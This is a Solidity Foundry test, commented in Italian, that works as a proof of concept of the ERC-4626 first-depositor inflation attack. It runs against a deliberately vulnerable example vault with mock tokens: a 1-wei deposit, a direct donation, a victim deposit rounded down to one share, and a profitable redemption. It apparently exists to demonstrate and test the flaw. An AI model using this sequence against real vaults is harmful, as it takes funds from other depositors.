// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// PoC di riferimento: inflation attack del primo depositante su un vault 4626-like.
// Esegui: forge test --match-path "examples/poc/ERC4626Inflation_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {InflationVault, IERC20} from "../vulnerable/InflationVault.sol";

/// ERC20 minimale per il test.
contract MockERC20 is IERC20 {
    mapping(address => uint256) public override balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address sp, uint256 amt) external returns (bool) {
        allowance[msg.sender][sp] = amt; return true;
    }
    function transfer(address to, uint256 amt) external override returns (bool) {
        balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true;
    }
    function transferFrom(address f, address t, uint256 amt) external override returns (bool) {
        if (allowance[f][msg.sender] != type(uint256).max)
            allowance[f][msg.sender] -= amt;
        balanceOf[f] -= amt; balanceOf[t] += amt; return true;
    }
}

contract ERC4626InflationPoC is Test {
    MockERC20 token;
    InflationVault vault;
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        token = new MockERC20();
        vault = new InflationVault(IERC20(address(token)));
        token.mint(attacker, 1e18 + 1);   // 1 wei per il deposito + 1e18 per la donazione
        token.mint(victim, 1.9e18);
    }

    function test_exploit() public {
        uint256 attackerStart = token.balanceOf(attacker);

        // 1) l'attaccante deposita 1 wei -> 1 share
        vm.startPrank(attacker);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1);
        // 2) dona 1e18 direttamente al vault: totalAssets sale, totalSupply resta 1
        token.transfer(address(vault), 1e18);
        vm.stopPrank();

        // 3) la vittima deposita 1.9e18: per arrotondamento riceve solo 1 share
        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1.9e18);
        vm.stopPrank();

        // 4) l'attaccante riscatta la sua share e si porta via piu di quanto speso
        vm.startPrank(attacker);
        uint256 shares = vault.balanceOf(attacker);
        vault.redeem(shares);
        vm.stopPrank();

        uint256 attackerEnd = token.balanceOf(attacker);
        // INVARIANTE DI PROFITTO: l'attaccante guadagna a spese della vittima
        assertGt(attackerEnd, attackerStart, "nessun profitto");
    }
}
